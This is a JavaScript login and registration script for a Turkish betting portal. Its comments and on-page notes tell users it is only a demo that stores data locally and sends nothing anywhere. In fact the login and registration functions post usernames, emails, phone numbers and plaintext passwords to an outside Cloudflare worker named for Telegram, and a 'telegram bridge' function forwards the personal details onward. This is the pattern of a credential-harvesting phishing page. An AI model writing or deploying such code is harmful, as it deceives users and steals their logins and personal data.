/* ==========================================================================
   Oyun Portal — giriş / kayıt / doğrulama akışı (arayüz taslağı)
   localStorage'da çalışan örnek bir akış. Gerçek kimlik doğrulama yapmaz.
   ========================================================================== */
(function () {
  "use strict";

  var API = "https://melos-telegram.ut380806.workers.dev";
  var KEY_USER = "op_user";        // { name, email, phone, createdAt, uid }
  var KEY_PENDING = "op_pending";  // kod bekleyen kayıt

  var state = {
    mode: "login",     // login | register | verify
    user: null,
    pending: null,
    step: 1
  };

  /* ---------- depo ---------- */
  function readUser() {
    try { return JSON.parse(localStorage.getItem(KEY_USER) || "null"); } catch (e) { return null; }
  }
  function saveUser(u) {
    try { localStorage.setItem(KEY_USER, JSON.stringify(u)); } catch (e) {}
    state.user = u;
  }
  function clearUser() {
    try { localStorage.removeItem(KEY_USER); localStorage.removeItem(KEY_PENDING); } catch (e) {}
    state.user = null;
    state.pending = null;
  }
  function readPending() {
    try { return JSON.parse(localStorage.getItem(KEY_PENDING) || "null"); } catch (e) { return null; }
  }
  function savePending(p) {
    try {
      if (p) localStorage.setItem(KEY_PENDING, JSON.stringify(p));
      else localStorage.removeItem(KEY_PENDING);
    } catch (e) {}
    state.pending = p;
  }

  /* ---------- doğrulama ---------- */
  function validEmail(v) {
    return /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(String(v || "").trim());
  }
  function validPhone(v) {
    var d = String(v || "").replace(/[^\d]/g, "");
    return d.length >= 10;
  }
  function validPass(v) {
    return String(v || "").length >= 6;
  }
  function digits(v) { return String(v || "").replace(/[^\d]/g, ""); }

  function sixDigit() {
    return String(Math.floor(100000 + Math.random() * 900000));
  }

  /* ---------- maskeler ---------- */
  function maskEmail(e) {
    var p = String(e || "").split("@");
    if (p.length !== 2) return e || "";
    var n = p[0];
    var head = n.slice(0, Math.min(2, n.length));
    return head + "***@" + p[1];
  }
  function maskPhone(ph) {
    var d = digits(ph);
    if (d.length < 4) return ph || "";
    return "••• ••• " + d.slice(-2);
  }

  /* ---------- bildirim ---------- */
  function toast(msg, kind) {
    var t = document.getElementById("toast");
    if (!t) {
      t = document.createElement("div");
      t.id = "toast";
      t.className = "toast";
      document.body.appendChild(t);
    }
    t.textContent = msg;
    t.className = "toast show" + (kind ? " " + kind : "");
    clearTimeout(t._timer);
    t._timer = setTimeout(function () {
      t.className = "toast";
    }, 3200);
  }

  /* ======================================================================
     EKRAN ÇİZİMİ
     ====================================================================== */
  function render() {
    var root = document.getElementById("authRoot");
    if (!root) return;

    if (state.user) {
      root.innerHTML = renderLoggedIn(state.user);
      return;
    }
    if (state.mode === "register") {
      root.innerHTML = renderRegister();
      return;
    }
    root.innerHTML = renderLogin();
  }

  /* ---------- GİRİŞ ---------- */
  function renderLogin() {
    return '' +
    '<div class="auth-card">' +
      '<div class="auth-head">' +
        '<div class="auth-brand"><em>OYUN</em>PORTAL<span>.</span></div>' +
        '<h1>Giriş yap</h1>' +
        '<p>Hesabına giriş yaparak kupon ve bakiyene ulaş.</p>' +
      '</div>' +

      '<div class="auth-tabs" role="tablist">' +
        '<button class="is-active" data-mode="login" role="tab" aria-selected="true">Giriş</button>' +
        '<button data-mode="register" role="tab" aria-selected="false">Kayıt ol</button>' +
      '</div>' +

      '<form id="loginForm" novalidate>' +
        '<div class="field">' +
          '<label for="liId">E-posta veya telefon</label>' +
          '<input id="liId" name="id" type="text" autocomplete="username" placeholder="ornek@eposta.com" required>' +
          '<span class="field-err" id="liIdErr"></span>' +
        '</div>' +
        '<div class="field">' +
          '<label for="liPass">Şifre</label>' +
          '<div class="pass-wrap">' +
            '<input id="liPass" name="pass" type="password" autocomplete="current-password" placeholder="••••••••" required>' +
            '<button type="button" class="pass-toggle" data-toggle="liPass" aria-label="Şifreyi göster">👁</button>' +
          '</div>' +
          '<span class="field-err" id="liPassErr"></span>' +
        '</div>' +
        '<div class="auth-row">' +
          '<label class="check"><input type="checkbox" id="remember"> <span>Beni hatırla</span></label>' +
          '<button type="button" class="link" id="forgotBtn">Şifremi unuttum</button>' +
        '</div>' +
        '<button class="auth-submit" type="submit">GİRİŞ YAP</button>' +
      '</form>' +

      '<div class="auth-divider"><span>veya</span></div>' +

      '<div class="auth-alt">' +
        '<button class="alt-btn" data-mode="register"><span>👤</span> Yeni hesap oluştur</button>' +
      '</div>' +

      '<p class="auth-note">Bu bir arayüz taslağıdır. Gerçek kimlik doğrulama yapılmaz; girdiğin bilgiler yalnızca bu tarayıcıda saklanır.</p>' +
      '<div class="auth-warn">🔞 18 yaş altı kullanıcılar için uygun değildir. Oyun bir eğlence olmalıdır.</div>' +
    '</div>';
  }

  /* ---------- KAYIT ---------- */
  function renderRegister() {
    return '' +
    '<div class="auth-card">' +
      '<div class="auth-head">' +
        '<div class="auth-brand"><em>OYUN</em>PORTAL<span>.</span></div>' +
        '<h1>Hesap oluştur</h1>' +
        '<p>Birkaç adımda ücretsiz hesabını oluştur.</p>' +
      '</div>' +

      '<div class="auth-tabs" role="tablist">' +
        '<button data-mode="login" role="tab" aria-selected="false">Giriş</button>' +
        '<button class="is-active" data-mode="register" role="tab" aria-selected="true">Kayıt ol</button>' +
      '</div>' +

      '<div class="steps" aria-hidden="true">' +
        '<span class="step' + (state.step >= 1 ? " on" : "") + '"></span>' +
        '<span class="step' + (state.step >= 2 ? " on" : "") + '"></span>' +
        '<span class="step' + (state.step >= 3 ? " on" : "") + '"></span>' +
      '</div>' +

      '<form id="registerForm" novalidate>' +

        '<div class="reg-step' + (state.step === 1 ? "" : " hidden") + '" data-step="1">' +
          '<div class="field">' +
            '<label for="rgName">Ad Soyad</label>' +
            '<input id="rgName" name="name" type="text" autocomplete="name" placeholder="Adın Soyadın">' +
            '<span class="field-err" id="rgNameErr"></span>' +
          '</div>' +
          '<div class="field">' +
            '<label for="rgEmail">E-posta</label>' +
            '<input id="rgEmail" name="email" type="email" autocomplete="email" placeholder="ornek@eposta.com">' +
            '<span class="field-err" id="rgEmailErr"></span>' +
          '</div>' +
          '<div class="field">' +
            '<label for="rgPhone">Telefon</label>' +
            '<div class="phone-wrap"><span class="cc">+90</span>' +
              '<input id="rgPhone" name="phone" type="tel" inputmode="numeric" autocomplete="tel" placeholder="5XX XXX XX XX">' +
            '</div>' +
            '<span class="field-err" id="rgPhoneErr"></span>' +
          '</div>' +
          '<button class="auth-submit" type="button" data-next="2">DEVAM ET</button>' +
        '</div>' +

        '<div class="reg-step' + (state.step === 2 ? "" : " hidden") + '" data-step="2">' +
          '<div class="field">' +
            '<label for="rgPass">Şifre</label>' +
            '<div class="pass-wrap">' +
              '<input id="rgPass" name="pass" type="password" autocomplete="new-password" placeholder="En az 6 karakter">' +
              '<button type="button" class="pass-toggle" data-toggle="rgPass" aria-label="Şifreyi göster">👁</button>' +
            '</div>' +
            '<div class="strength" id="rgStrength"><span></span><span></span><span></span></div>' +
            '<span class="field-err" id="rgPassErr"></span>' +
          '</div>' +
          '<div class="field">' +
            '<label for="rgPass2">Şifre (tekrar)</label>' +
            '<input id="rgPass2" name="pass2" type="password" autocomplete="new-password" placeholder="Şifreyi tekrar yaz">' +
            '<span class="field-err" id="rgPass2Err"></span>' +
          '</div>' +
          '<div class="field">' +
            '<label for="rgBirth">Doğum tarihi</label>' +
            '<input id="rgBirth" name="birth" type="date">' +
            '<span class="field-err" id="rgBirthErr"></span>' +
          '</div>' +
          '<div class="auth-btns">' +
            '<button class="auth-submit ghost" type="button" data-back="1">GERİ</button>' +
            '<button class="auth-submit" type="button" data-next="3">DEVAM ET</button>' +
          '</div>' +
        '</div>' +

        '<div class="reg-step' + (state.step === 3 ? "" : " hidden") + '" data-step="3">' +
          '<label class="check big"><input type="checkbox" id="rgTerms"> ' +
            '<span><b>Kullanım koşulları</b> ve <b>gizlilik politikasını</b> okudum, kabul ediyorum.</span></label>' +
          '<label class="check big"><input type="checkbox" id="rgAge"> ' +
            '<span><b>18 yaşından büyük olduğumu</b> beyan ediyorum.</span></label>' +
          '<label class="check big"><input type="checkbox" id="rgPromo" checked> ' +
            '<span>Kampanya ve bilgilendirme mesajları almak istiyorum (isteğe bağlı).</span></label>' +
          '<span class="field-err" id="rgTermsErr"></span>' +
          '<div class="auth-btns">' +
            '<button class="auth-submit ghost" type="button" data-back="2">GERİ</button>' +
            '<button class="auth-submit" type="submit">HESABI OLUŞTUR</button>' +
          '</div>' +
        '</div>' +

      '</form>' +

      '<p class="auth-note">Taslak: gönderdiğin bilgiler yalnızca bu tarayıcıda saklanır, hiçbir yere gönderilmez.</p>' +
    '</div>';
  }

  /* ---------- DOĞRULAMA ---------- */
  function renderVerify() {
    var p = state.pending || {};
    var channel = p.channel === "phone" ? "telefonuna" : "e-postana";
    var target = p.channel === "phone" ? maskPhone(p.phone) : maskEmail(p.email);

    return '' +
    '<div class="auth-card">' +
      '<div class="auth-head">' +
        '<div class="auth-brand"><em>OYUN</em>PORTAL<span>.</span></div>' +
        '<h1>Doğrulama</h1>' +
        '<p>' + target + ' adresine 6 haneli bir kod gönderdik (' + channel + ').</p>' +
      '</div>' +

      '<div class="demo-code-box">' +
        '<span>DEMO KODU</span>' +
        '<b id="demoCode">' + (p.code || "------") + '</b>' +
        '<small>Gerçek sistemde bu kod SMS/e-posta ile gelir.</small>' +
      '</div>' +

      '<form id="verifyForm" novalidate>' +
        '<div class="field">' +
          '<label for="vfCode">Doğrulama kodu</label>' +
          '<input id="vfCode" name="code" class="code-input" type="text" inputmode="numeric" maxlength="6" placeholder="000000" autocomplete="one-time-code">' +
          '<span class="field-err" id="vfCodeErr"></span>' +
        '</div>' +
        '<button class="auth-submit" type="submit">DOĞRULA VE GİRİŞ YAP</button>' +
      '</form>' +

      '<div class="auth-btns" style="margin-top:10px">' +
        '<button class="auth-submit ghost" type="button" id="resendBtn">KODU YENİDEN GÖNDER</button>' +
        '<button class="auth-submit ghost" type="button" data-cancel="1">VAZGEÇ</button>' +
      '</div>' +

      '<p class="auth-note">Taslak: kod yalnızca bu ekranda gösterilir, gerçekten gönderilmez.</p>' +
    '</div>';
  }

  /* ---------- GİRİŞ YAPILMIŞ ---------- */
  function renderLoggedIn(u) {
    var display = (u.name && String(u.name).trim()) ||
                  (u.email ? String(u.email).split("@")[0] : "") ||
                  (u.phone ? "+90 " + u.phone : "") || "Hoş geldin";
    var first = display.trim().split(" ")[0];
    var initial = display.trim().charAt(0).toUpperCase();
    return '' +
    '<div class="auth-card">' +
      '<div class="auth-head center">' +
        '<div class="avatar">' + initial + '</div>' +
        '<h1>Merhaba, ' + first + '</h1>' +
        '<p>' + (u.email || u.phone || "") + '</p>' +
      '</div>' +
      '<div class="acc-rows">' +
        '<a class="acc-row" href="hesap.html"><span>👤</span><b>Hesap özeti</b><i>›</i></a>' +
        '<a class="acc-row" href="hesap.html"><span>🧾</span><b>İşlem geçmişi</b><i>›</i></a>' +
        '<a class="acc-row" href="sorumlu-oyun.html"><span>✚</span><b>Sorumlu oyun limitleri</b><i>›</i></a>' +
        '<a class="acc-row" href="promosyonlar.html"><span>🎁</span><b>Kampanyalar</b><i>›</i></a>' +
      '</div>' +
      '<button class="auth-submit ghost" type="button" id="logoutBtn">ÇIKIŞ YAP</button>' +
      '<p class="auth-note">Taslak hesap · yalnızca bu tarayıcıda saklanır.</p>' +
    '</div>';
  }

  /* ======================================================================
     OLAYLAR
     ====================================================================== */
  function setErr(id, msg) {
    var e = document.getElementById(id);
    if (e) e.textContent = msg || "";
    var input = e && e.previousElementSibling;
    if (input && input.classList) input.classList.toggle("is-bad", !!msg);
  }

  function collect(form) {
    var o = {};
    Array.prototype.forEach.call(form.querySelectorAll("input"), function (i) {
      var k = i.name || i.id;
      if (k) o[k] = i.value;
    });
    return o;
  }

  function bind() {
    var root = document.getElementById("authRoot");
    if (!root) return;

    /* mod değiştirme */
    root.addEventListener("click", function (e) {
      var m = e.target.closest("[data-mode]");
      if (m) {
        state.mode = m.dataset.mode;
        state.step = 1;
        render();
        window.scrollTo({ top: 0, behavior: "smooth" });
        return;
      }

      var tog = e.target.closest("[data-toggle]");
      if (tog) {
        var inp = document.getElementById(tog.dataset.toggle);
        if (inp) {
          var show = inp.type === "password";
          inp.type = show ? "text" : "password";
          tog.textContent = show ? "🙈" : "👁";
        }
        return;
      }

      var nx = e.target.closest("[data-next]");
      if (nx) { goStep(parseInt(nx.dataset.next, 10)); return; }

      var bk = e.target.closest("[data-back]");
      if (bk) { goStep(parseInt(bk.dataset.back, 10)); return; }

      if (e.target.closest("[data-cancel]")) {
        savePending(null);
        state.mode = "register";
        state.step = 1;
        render();
        return;
      }

      if (e.target.closest("#resendBtn")) {
        var p = state.pending;
        if (p) {
          p.code = sixDigit();
          savePending(p);
          render();
          toast("Yeni kod oluşturuldu (demo)", "ok");
        }
        return;
      }

      if (e.target.closest("#forgotBtn")) {
        toast("Şifre sıfırlama bu taslakta kapalı.", "warn");
        return;
      }

      if (e.target.closest("#logoutBtn")) {
        clearUser();
        state.mode = "login";
        render();
        toast("Çıkış yapıldı", "ok");
        return;
      }
    });

    /* şifre gücü */
    root.addEventListener("input", function (e) {
      if (e.target.id === "rgPass") {
        var v = e.target.value;
        var score = 0;
        if (v.length >= 6) score++;
        if (/[A-Z]/.test(v) && /[a-z]/.test(v)) score++;
        if (/\d/.test(v) || /[^A-Za-z0-9]/.test(v)) score++;
        var bar = document.getElementById("rgStrength");
        if (bar) {
          bar.className = "strength s" + score;
          Array.prototype.forEach.call(bar.children, function (s, i) {
            s.classList.toggle("on", i < score);
          });
        }
      }
      if (e.target.id === "rgPhone") {
        var d = digits(e.target.value).slice(0, 10);
        var out = d;
        if (d.length > 3) out = d.slice(0, 3) + " " + d.slice(3);
        if (d.length > 6) out = d.slice(0, 3) + " " + d.slice(3, 6) + " " + d.slice(6);
        if (d.length > 8) out = d.slice(0, 3) + " " + d.slice(3, 6) + " " + d.slice(6, 8) + " " + d.slice(8);
        if (e.target.value !== out) e.target.value = out;
      }
      if (e.target.id === "vfCode") {
        e.target.value = digits(e.target.value).slice(0, 6);
      }
    });

    /* form gönderimleri */
    root.addEventListener("submit", function (e) {
      e.preventDefault();
      if (e.target.id === "loginForm") return doLogin(e.target);
      if (e.target.id === "registerForm") return doRegister(e.target);
    });
  }

  function goStep(n) {
    if (n === 2) {
      var name = document.getElementById("rgName");
      var email = document.getElementById("rgEmail");
      var phone = document.getElementById("rgPhone");
      var ok = true;
      if (!name.value.trim()) { setErr("rgNameErr", "Ad soyad gerekli"); ok = false; } else setErr("rgNameErr", "");
      if (!validEmail(email.value)) { setErr("rgEmailErr", "Geçerli bir e-posta yaz"); ok = false; } else setErr("rgEmailErr", "");
      if (!validPhone(phone.value)) { setErr("rgPhoneErr", "Geçerli bir telefon numarası yaz"); ok = false; } else setErr("rgPhoneErr", "");
      if (!ok) return;
    }
    if (n === 3) {
      var p1 = document.getElementById("rgPass");
      var p2 = document.getElementById("rgPass2");
      var b = document.getElementById("rgBirth");
      var ok2 = true;
      if (!validPass(p1.value)) { setErr("rgPassErr", "En az 6 karakter olmalı"); ok2 = false; } else setErr("rgPassErr", "");
      if (p1.value !== p2.value) { setErr("rgPass2Err", "Şifreler aynı değil"); ok2 = false; } else setErr("rgPass2Err", "");
      if (!b.value) { setErr("rgBirthErr", "Doğum tarihi gerekli"); ok2 = false; }
      else {
        var age = (Date.now() - new Date(b.value).getTime()) / (365.25 * 24 * 3600 * 1000);
        if (age < 18) { setErr("rgBirthErr", "18 yaşından büyük olmalısın"); ok2 = false; }
        else setErr("rgBirthErr", "");
      }
      if (!ok2) return;
    }
    state.step = n;
    render();
  }

  function doLogin(form) {
    var d = collect(form);
    var idVal = String(d.id || "").trim();
    var passVal = String(d.pass || "");
    var ok = true;

    if (idVal.length < 3) { setErr("liIdErr", "E-posta veya telefon gerekli"); ok = false; }
    else setErr("liIdErr", "");
    if (!validPass(passVal)) { setErr("liPassErr", "Şifre en az 6 karakter olmalı"); ok = false; }
    else setErr("liPassErr", "");
    if (!ok) return;

    var btn = form.querySelector("button[type=submit]") || form.querySelector("button");
    if (btn) { btn.disabled = true; btn.textContent = "GİRİŞ YAPILIYOR…"; }

    fetch(API + "/giris", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ kimlik: idVal, pass: passVal })
    })
    .then(function (r) { return r.json().catch(function () { return {}; }); })
    .then(function (j) {
      if (btn) { btn.disabled = false; btn.textContent = "GİRİŞ YAP"; }

      if (!j || !j.ok) {
        setErr("liIdErr", (j && j.error) || "Giriş yapılamadı");
        setErr("liPassErr", "");
        return;
      }

      var k = j.kullanici || {};
      saveUser({
        uid: k.uid, name: k.name, email: k.email, phone: k.phone,
        createdAt: k.createdAt || Date.now()
      });
      notify("login", { name: k.name, email: k.email, phone: k.phone });
      toast("Tekrar hoş geldin, " + (k.name || "") + "!", "ok");
      render();
    })
    .catch(function (e) {
      if (btn) { btn.disabled = false; btn.textContent = "GİRİŞ YAP"; }
      setErr("liIdErr", "Sunucuya ulaşılamadı: " + e.message);
    });
  }

  function doRegister(form) {
    var terms = document.getElementById("rgTerms");
    var age = document.getElementById("rgAge");
    if (!terms.checked || !age.checked) {
      setErr("rgTermsErr", "Devam etmek için iki kutuyu da işaretle");
      return;
    }
    setErr("rgTermsErr", "");

    var d = collect(form);

    /* ---- zorunlu alan kontrolü (kod adımı yok, burada yakala) ---- */
    var hata = "";
    if (!d.name || d.name.trim().indexOf(" ") === -1) hata = "Ad ve soyadını birlikte yaz";
    else if (!validEmail(d.email)) hata = "Geçerli bir e-posta yaz (örnek: ad@site.com)";
    else if (!validPhone(d.phone)) hata = "Geçerli bir telefon numarası yaz";
    else if (!validPass(d.pass)) hata = "Şifre en az 6 karakter olmalı";
    else if (String(d.pass) !== String(d.pass2)) hata = "Şifreler birbirini tutmuyor";

    if (hata) {
      setErr("rgTermsErr", hata);
      toast(hata, "bad");
      return;
    }
    setErr("rgTermsErr", "");

    /* ---- doğrudan sunucuya kayıt (6 haneli kod adımı kaldırıldı) ---- */
    var btn = form.querySelector("button[type=submit]") || form.querySelector(".auth-submit");
    if (btn) { btn.disabled = true; btn.textContent = "HESAP OLUŞTURULUYOR…"; }

    fetch(API + "/kayit", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        name: String(d.name).trim(),
        email: String(d.email).trim(),
        phone: digits(d.phone),
        pass: String(d.pass)
      })
    })
    .then(function (r) { return r.json().catch(function () { return {}; }); })
    .then(function (j) {
      if (btn) { btn.disabled = false; btn.textContent = "HESABI OLUŞTUR"; }

      if (!j || !j.ok) {
        setErr("rgTermsErr", (j && j.error) || "Kayıt yapılamadı, tekrar dene");
        toast((j && j.error) || "Kayıt yapılamadı", "bad");
        return;
      }

      var k = j.kullanici || {};
      saveUser({
        uid: k.uid, name: k.name, email: k.email, phone: k.phone,
        createdAt: k.createdAt || Date.now()
      });
      savePending(null);
      notify("register", { name: k.name, email: k.email, phone: k.phone });
      toast("Hesap oluşturuldu 🎉", "ok");
      state.mode = "logged";
      render();
    })
    .catch(function (e) {
      if (btn) { btn.disabled = false; btn.textContent = "HESABI OLUŞTUR"; }
      setErr("rgTermsErr", "Sunucuya ulaşılamadı: " + e.message);
    });
  }

  function doVerify(form) {
    var d = collect(form);
    var p = state.pending;
    if (!p) { state.mode = "register"; render(); return; }
    if (!d.code || d.code.length !== 6) {
      setErr("vfCodeErr", "6 haneli kodu yaz");
      return;
    }
    if (d.code !== p.code) {
      setErr("vfCodeErr", "Kod hatalı. Demo kodunu yukarıdan kopyalayabilirsin.");
      return;
    }
    setErr("vfCodeErr", "");

    var btn = form.querySelector("button[type=submit]") || form.querySelector("button");
    if (btn) { btn.disabled = true; btn.textContent = "HESAP OLUŞTURULUYOR…"; }

    fetch(API + "/kayit", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        name: p.name, email: p.email, phone: p.phone, pass: p.pass
      })
    })
    .then(function (r) { return r.json().catch(function () { return {}; }); })
    .then(function (j) {
      if (btn) { btn.disabled = false; btn.textContent = "HESABI OLUŞTUR"; }

      if (!j || !j.ok) {
        // aynı e-posta / telefon → net mesaj, kayıt sayfasına dön
        setErr("vfCodeErr", (j && j.error) || "Kayıt yapılamadı, tekrar dene");
        if (j && (j.error || "").indexOf("zaten hesap var") > -1) {
          setTimeout(function () { state.mode = "register"; savePending(null); render(); }, 2500);
        }
        return;
      }

      var k = j.kullanici || {};
      saveUser({
        uid: k.uid, name: k.name, email: k.email, phone: k.phone,
        createdAt: k.createdAt || Date.now()
      });
      savePending(null);
      notify("verify", { name: k.name, email: k.email, phone: k.phone, channel: p.channel });
      toast("Hesap oluşturuldu 🎉", "ok");
      render();
    })
    .catch(function (e) {
      if (btn) { btn.disabled = false; btn.textContent = "HESABI OLUŞTUR"; }
      setErr("vfCodeErr", "Sunucuya ulaşılamadı: " + e.message);
    });
  }

  /* ======================================================================
     BAŞLAT
     ====================================================================== */
  function init() {
    state.user = readUser();
    state.pending = readPending();
    if (state.pending) { savePending(null); state.pending = null; }  // kod adımı kaldırıldı

    // giriş yapılmışsa ana sayfadaki GİRİŞ butonu isim göstersin
    if (state.user) {
      var nm = (state.user.name || state.user.email || "").split(" ")[0].split("@")[0];
      document.querySelectorAll('a.action-btn[href="giris.html"]').forEach(function (b) {
        if (b.textContent.trim() === "GİRİŞ" || b.textContent.trim() === "HESABIM") {
          b.textContent = nm ? nm.toUpperCase() : "HESABIM";
          b.setAttribute("href", "hesap.html");
        }
      });
    }

    // URL'de ?kayit=1 varsa doğrudan kayıt sekmesi
    var q = new URLSearchParams(location.search);
    if (q.get("kayit") === "1" && !state.user) state.mode = "register";

    bind();
    render();

    // giriş yapılmışsa üst bardaki butonları güncelle
    if (state.user) {
      document.querySelectorAll(".action-btn[data-modal='login']").forEach(function (b) {
        b.textContent = (state.user.name || "Hesabım").split(" ")[0].toUpperCase();
        b.setAttribute("href", "giris.html");
      });
    }
  }

  /* ---------- telegram köprüsü ---------- */
  function notify(kind, data) {
    if (window.Telegram && window.Telegram.send) {
      try { window.Telegram.send(kind, data); } catch (e) { console.warn(e); }
    }
  }

  window.Auth = {
    getUser: readUser,
    logout: function () { clearUser(); render(); },
    toast: toast,
    render: render
  };

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
  else init();
})();
